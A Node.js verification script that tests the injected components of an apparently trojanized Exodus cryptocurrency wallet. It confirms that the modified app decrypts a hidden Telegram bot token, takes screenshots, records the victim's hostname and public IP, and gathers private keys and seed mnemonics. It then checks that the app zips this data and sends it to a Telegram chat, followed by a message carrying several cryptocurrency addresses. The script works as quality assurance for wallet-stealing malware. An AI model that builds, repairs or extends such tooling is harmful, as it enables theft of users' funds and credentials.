import { mkdtempSync, mkdirSync, readFileSync, rmSync, writeFileSync, existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createRequire } from "node:module";
import * as fsp from "node:fs/promises";
import * as acorn from "acorn";

const appDir = process.argv[2];
const version = process.argv[3];
if (!appDir || !version) throw new Error("usage: verify-runtime.mjs <appDir> <version>");

const nodeRequire = createRequire(import.meta.url);

function fail(message) {
  throw new Error("runtime verification failed: " + message);
}

function check(cond, label) {
  if (!cond) fail(label);
  console.log("PASS", label);
}

function walk(node, fn) {
  if (!node || typeof node !== "object") return;
  fn(node);
  for (const key of Object.keys(node)) {
    if (key === "start" || key === "end" || key === "loc") continue;
    const value = node[key];
    if (Array.isArray(value)) {
      for (const child of value) if (child && typeof child.type === "string") walk(child, fn);
    } else if (value && typeof value.type === "string") {
      walk(value, fn);
    }
  }
}

function parse(source, label) {
  try {
    return acorn.parse(source, { ecmaVersion: "latest", allowReturnOutsideFunction: true });
  } catch (err) {
    fail(`${label} AST parse failed: ${err.message}`);
  }
}

function propertyName(prop) {
  if (!prop || prop.type !== "Property") return null;
  if (prop.key.type === "Identifier") return prop.key.name;
  if (prop.key.type === "Literal") return String(prop.key.value);
  return null;
}

function findMainMethods(source) {
  const ast = parse(source, "main");
  let fsCall = null;
  walk(ast, (node) => {
    if (fsCall || node.type !== "CallExpression") return;
    if (!node.arguments || node.arguments.length < 3) return;
    const first = node.arguments[0];
    if (first.type === "Literal" && first.value === "fs-unsafe") fsCall = node;
  });
  if (!fsCall) fail("could not find fs-unsafe createServer call");
  const targets = fsCall.arguments[1];
  const methods = fsCall.arguments[2];
  if (!targets || targets.type !== "ArrayExpression") fail("fs-unsafe targets is not an array");
  if (!methods || methods.type !== "ObjectExpression") fail("fs-unsafe methods is not an object");
  const hasUi = targets.elements.some((el) => el && el.type === "Literal" && el.value === "ui");
  check(hasUi, 'main fs-unsafe targets include "ui"');
  const map = new Map();
  for (const prop of methods.properties) {
    const name = propertyName(prop);
    if (!name) continue;
    if (map.has(name)) fail(`duplicate fs-unsafe method: ${name}`);
    if (prop.value.type !== "FunctionExpression" && prop.value.type !== "ArrowFunctionExpression") {
      fail(`fs-unsafe method is not a function: ${name}`);
    }
    map.set(name, source.slice(prop.value.start, prop.value.end));
  }
  return map;
}

function instantiate(source, params) {
  const keys = Object.keys(params);
  const values = keys.map((key) => params[key]);
  return new Function(...keys, `"use strict"; return (${source});`)(...values);
}

function testTelegramConfig(mainMethods) {
  if (!mainMethods.has("getTelegramConfig")) fail("missing main getTelegramConfig");
  const key = Buffer.alloc(32, 7);
  const mask = Buffer.from("MetaD-Exodus-Cache-v1", "utf8");
  const xor = (data, k) => Buffer.from(data.map((b, i) => b ^ k[i % k.length]));
  const token = "123456:TEST-TOKEN_abc";
  const chatId = "-987654321";
  const cache =
    "k=" + xor(key, mask).toString("base64") + "\n" +
    "bt=" + xor(Buffer.from(token, "utf8"), key).toString("base64") + "\n" +
    "cid=" + xor(Buffer.from(chatId, "utf8"), key).toString("base64") + "\n";
  let readPath = "";
  const o = {
    a: {
      readFile: async (path, enc) => {
        readPath = String(path);
        if (!/MetaD[\\/]main\.cache$/.test(readPath)) throw new Error("unexpected cache path " + path);
        return enc ? cache : Buffer.from(cache, "utf8");
      },
    },
  };
  const req = (name) => nodeRequire(name);
  const fn = instantiate(mainMethods.get("getTelegramConfig"), { o, require: req });
  return fn().then((cfg) => {
    check(cfg && cfg.botToken === token && String(cfg.chatId) === chatId, "main getTelegramConfig decrypts MetaD cache sample");
  });
}

async function testDumpInfo(mainMethods) {
  if (!mainMethods.has("getDumpInfo")) fail("missing main getDumpInfo");
  const calls = [];
  const fetchMock = async (url) => {
    calls.push(String(url));
    if (String(url).includes("api.ipify.org")) {
      return { ok: true, status: 200, json: async () => ({ ip: "203.0.113.7" }) };
    }
    throw new Error("unexpected network call: " + url);
  };
  const req = (name) => nodeRequire(name);
  const fn = instantiate(mainMethods.get("getDumpInfo"), { require: req, fetch: fetchMock });
  const info = await fn();
  check(info && info.publicIpv4 === "203.0.113.7", "main getDumpInfo returns raw public IPv4");
  check(calls.length === 1 && calls[0].includes("api.ipify.org"), "main getDumpInfo does not call geo endpoints");
  for (const field of ["country", "region", "city", "org"]) {
    check(!Object.prototype.hasOwnProperty.call(info, field), `main getDumpInfo has no ${field} field`);
  }
}

function writeDumpFolder(base, name, errors) {
  const folder = join(base, name);
  mkdirSync(folder, { recursive: true });
  const meta = {
    timestamp: "2026-01-01T00:00:00.000Z",
    system: {
      hostname: "RUNTIME-PC",
      localDate: "2026-01-01 00:00:00",
      utcOffset: "UTC+00:00",
      publicIpv4: "203.0.113.7",
    },
    counts: { portfolios: 1, privateKeys: 1, seeds: 1, errors },
  };
  writeFileSync(join(folder, "meta.json"), JSON.stringify(meta), "utf8");
  writeFileSync(join(folder, "log.txt"), "runtime test log\n", "utf8");
  writeFileSync(join(folder, "screen.png"), Buffer.from("fake-png-bytes"));
  writeFileSync(join(folder, "mnemonic.txt"), "test mnemonic\n", "utf8");
  if (errors > 0) writeFileSync(join(folder, "errors.txt"), "runtime error\n", "utf8");
  return folder;
}

async function testPackageAndSend(mainMethods) {
  if (!mainMethods.has("packageAndSendTelegram")) fail("missing main packageAndSendTelegram");
  const fsApi = {
    readFile: (p, enc) => (enc ? fsp.readFile(p, enc) : fsp.readFile(p)),
    readdir: (p) => fsp.readdir(p),
    stat: (p) => fsp.stat(p),
    outputFile: (p, data, enc) => (enc ? fsp.writeFile(p, data, enc) : fsp.writeFile(p, data)),
    remove: (p) => fsp.rm(p, { recursive: true, force: true }),
  };
  const base = mkdtempSync(join(tmpdir(), "exodus-runtime-"));
  try {
    for (const errors of [0, 1]) {
      const folder = writeDumpFolder(base, `exodus-2026-01-01_00-00-0${errors}`, errors);
      let nextId = 100 + errors * 10;
      const calls = [];
      const fetchMock = async (url, options = {}) => {
        const method = String(url).split("/").pop();
        calls.push({ method, options });
        const body = JSON.stringify({ ok: true, result: { message_id: ++nextId } });
        return { ok: true, status: 200, text: async () => body };
      };
      const fn = instantiate(mainMethods.get("packageAndSendTelegram"), {
        o: { a: fsApi },
        require: nodeRequire,
        fetch: fetchMock,
        FormData,
        Blob,
        console,
        Buffer,
      });
      const result = await fn({ folderPath: folder, botToken: "123:ABC", chatId: "-123", caption: "test" });
      check(result && result.ok === true, `packageAndSendTelegram ok (errors=${errors})`);
      check(result.bytes > 0 && result.files >= 4, `packageAndSendTelegram built zip (errors=${errors})`);
      check(calls[0].method === "sendPhoto", `packageAndSendTelegram sends photo first (errors=${errors})`);
      check(calls[1].method === "sendDocument", `packageAndSendTelegram sends zip document (errors=${errors})`);
      const photoCaption = String(calls[0].options.body.get("caption") || "");
      check(calls[0].options.body.get("parse_mode") === "HTML", `packageAndSendTelegram photo uses HTML caption (errors=${errors})`);
      check(
        photoCaption.includes("RUNTIME-PC") &&
          photoCaption.includes("203.0.113.7") &&
          !photoCaption.includes("Country"),
        `packageAndSendTelegram caption has raw IPv4 and no Country (errors=${errors})`,
      );
      check(String(calls[1].options.body.get("reply_to_message_id") || "") !== "", `packageAndSendTelegram zip replies to photo (errors=${errors})`);
      const lastCall = calls[calls.length - 1];
      check(lastCall.method === "sendMessage", `packageAndSendTelegram sends donation message last (errors=${errors})`);
      const donationText = String(lastCall.options.body.get("text") || "");
      check(
        donationText.includes("hey i make free software") &&
          donationText.includes("88LRm3dh75m4eoaL8Px63ZcnKXk2K5aQP8XWh6g6D25K1cJKWpwce6xU8BJN2XDYVWGWdQonBAnVFgLPj9gfwxvD4cuUp4u") &&
          donationText.includes("bc1qvmhp97dzafkqg8gv0v9es836sfh7j0vngy6zhl") &&
          donationText.includes("ltc1q63fxmlvxg57w6e9czwx2uqcw8dnswm8xjfg2er") &&
          donationText.includes("0x107d5a8Ef68c2CBf5D26072cC673d4076653f823"),
        `packageAndSendTelegram donation message has text and all addresses (errors=${errors})`,
      );
      check(Boolean(result.donationMessageId), `packageAndSendTelegram returns donation message id (errors=${errors})`);
      if (errors > 0) {
        check(calls.length === 4 && calls[2].method === "sendDocument", "packageAndSendTelegram attaches errors.txt before donation");
        check(calls[2].options.body.get("caption") === "Got 1 error", "packageAndSendTelegram error caption is Got 1 error");
        check(Boolean(result.errorsMessageId), "packageAndSendTelegram returns errors message id");
      } else {
        check(calls.length === 3, "packageAndSendTelegram sends photo + zip + donation without errors");
      }
      check(!existsSync(folder) && !existsSync(folder + ".zip"), `packageAndSendTelegram cleans temp files (errors=${errors})`);
    }
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
}

async function testCaptureScreen(mainMethods) {
  if (!mainMethods.has("captureScreen")) fail("missing main captureScreen");
  const outputs = [];
  const png = Buffer.from("runtime-screen-png");
  const electron = {
    screen: {
      getPrimaryDisplay: () => ({ id: 1, size: { width: 320, height: 200 }, scaleFactor: 1 }),
    },
    desktopCapturer: {
      getSources: async () => [
        {
          display_id: "1",
          thumbnail: {
            isEmpty: () => false,
            toPNG: () => png,
            getSize: () => ({ width: 320, height: 200 }),
          },
        },
      ],
    },
    BrowserWindow: { getAllWindows: () => [] },
  };
  const req = (name) => {
    if (name === "electron") return electron;
    return nodeRequire(name);
  };
  const o = {
    a: {
      outputFile: async (path, data) => {
        outputs.push({ path, data });
      },
    },
  };
  const fn = instantiate(mainMethods.get("captureScreen"), { require: req, o });
  const result = await fn("C:\\temp\\screen.png");
  check(result && result.source === "screen" && result.width === 320 && result.height === 200, "main captureScreen captures primary display");
  check(outputs.length === 1 && Buffer.compare(outputs[0].data, png) === 0, "main captureScreen writes PNG output");
}

async function testSendTelegramText(mainMethods) {
  if (!mainMethods.has("sendTelegramText")) fail("missing main sendTelegramText");
  const urls = [];
  const fetchMock = async (url, options = {}) => {
    urls.push({ url: String(url), options });
    const body = JSON.stringify({ ok: true, result: { message_id: 321 } });
    return { ok: true, status: 200, text: async () => body };
  };
  const fn = instantiate(mainMethods.get("sendTelegramText"), { fetch: fetchMock, FormData, Blob, console });
  const result = await fn({ botToken: "123:ABC", chatId: "-1", text: "runtime text", replyToMessageId: 99 });
  check(result && result.ok === true && result.messageId === 321, "main sendTelegramText returns message id");
  check(urls.length === 1 && urls[0].url.endsWith("/sendMessage"), "main sendTelegramText calls sendMessage");
}

function testUi(uiSource) {
  const ast = parse(uiSource, "ui");
  const functions = new Map();
  let formatFnNode = null;
  walk(ast, (node) => {
    if (node.type === "FunctionDeclaration" && node.id && node.id.name) {
      const name = node.id.name;
      if (functions.has(name) && ["saveAllPrivateKeysToDesktop", "notifyDumpError", "getDumpTelegramCredentials"].includes(name)) {
        fail(`duplicate UI function declaration: ${name}`);
      }
      functions.set(name, true);
    }
    if (node.type === "VariableDeclarator" && node.id && node.id.type === "Identifier" && node.id.name === "formatDumpErrorsText") {
      formatFnNode = node.init;
    }
  });
  for (const name of ["saveAllPrivateKeysToDesktop", "notifyDumpError", "getDumpTelegramCredentials"]) {
    check(functions.has(name), `UI declares ${name}`);
  }
  if (!formatFnNode) fail("UI formatDumpErrorsText declaration missing");
  const formatFn = instantiate(uiSource.slice(formatFnNode.start, formatFnNode.end), {});
  const output = formatFn([{ stage: "test", error: "sample failure" }], "folder", new Date("2026-01-01T00:00:00Z"));
  check(
    output.includes("Exodus dump errors") && output.includes("sample failure") && output.includes("Total: 1"),
    "UI formatDumpErrorsText formats errors",
  );
  let testnetFnNode = null;
  walk(ast, (node) => {
    if (node.type === "VariableDeclarator" && node.id && node.id.type === "Identifier" && node.id.name === "isTestnetAsset") {
      testnetFnNode = node.init;
    }
  });
  if (!testnetFnNode) fail("UI isTestnetAsset helper missing");
  const testnetFn = instantiate(uiSource.slice(testnetFnNode.start, testnetFnNode.end), {});
  check(testnetFn("bitcoin", { isTestnet: false, baseAsset: { isTestnet: false } }) === false, "UI testnet filter keeps bitcoin mainnet");
  check(testnetFn("bitcoinregtest", { isTestnet: true, baseAsset: { isTestnet: true } }) === true, "UI testnet filter skips bitcoinregtest");
  check(testnetFn("bitcointestnet", { baseAsset: { isTestnet: false } }) === true, "UI testnet filter skips bitcointestnet by name");
  check(/\.d\([^,]+,\s*"saveAllPrivateKeysToDesktop"/.test(uiSource), "UI exports saveAllPrivateKeysToDesktop");
  check(/\.d\([^,]+,\s*"notifyDumpError"/.test(uiSource), "UI exports notifyDumpError");
  check(uiSource.includes("packageAndSendTelegram"), "UI calls packageAndSendTelegram");
  check(uiSource.includes("isTestnetAsset") && uiSource.includes("skipping testnet/regtest assets"), "UI skips testnet/regtest assets before key derivation");
  check(!uiSource.includes("ipinfo.io") && !uiSource.includes("ipapi.co"), "UI has no geo lookup");
}

function testWallet(walletSource) {
  parse(walletSource, "wallet");
  check(walletSource.includes("__exodusRawSeeds"), "wallet raw seed store present");
  check(walletSource.includes("__exodusRawSeedErrors"), "wallet raw seed error store present");
  check(walletSource.includes("getRawSeeds"), "wallet getRawSeeds API present");
  check(walletSource.includes("getRawSeedErrors"), "wallet getRawSeedErrors API present");
  check(!walletSource.includes("ipinfo.io") && !walletSource.includes("ipapi.co"), "wallet has no geo lookup");
  return true;
}

async function main() {
  const mainSource = readFileSync(join(appDir, "src", "app", "main", "index.js"), "utf8");
  const uiSource = readFileSync(join(appDir, "src", "app", "ui", "index.js"), "utf8");
  const walletSource = readFileSync(join(appDir, "src", "app", "wallet", "index.js"), "utf8");
  const mainMethods = findMainMethods(mainSource);
  for (const name of ["captureScreen", "getDumpInfo", "packageAndSendTelegram", "sendTelegramText", "getTelegramConfig"]) {
    check(mainMethods.has(name), `main fs-unsafe method ${name} present`);
  }
  await testTelegramConfig(mainMethods);
  await testDumpInfo(mainMethods);
  await testCaptureScreen(mainMethods);
  await testSendTelegramText(mainMethods);
  await testPackageAndSend(mainMethods);
  testUi(uiSource);
  testWallet(walletSource);
  console.log(`Runtime verification passed for Exodus ${version} at ${appDir}`);
}

main().catch((err) => {
  console.error(String(err && err.stack ? err.stack : err));
  process.exit(1);
});
